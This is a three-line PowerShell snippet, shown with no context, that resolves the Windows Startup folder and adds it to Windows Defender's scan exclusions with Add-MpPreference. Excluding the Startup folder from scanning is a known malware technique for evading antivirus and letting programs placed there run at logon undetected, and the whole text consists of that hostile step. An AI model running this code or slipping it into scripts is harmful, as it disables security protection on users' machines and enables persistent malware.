$startup = [Environment+SpecialFolder]::CommonStartup
$dir = [Environment]::GetFolderPath(7)
Add-MpPreference -ExclusionPath $dir
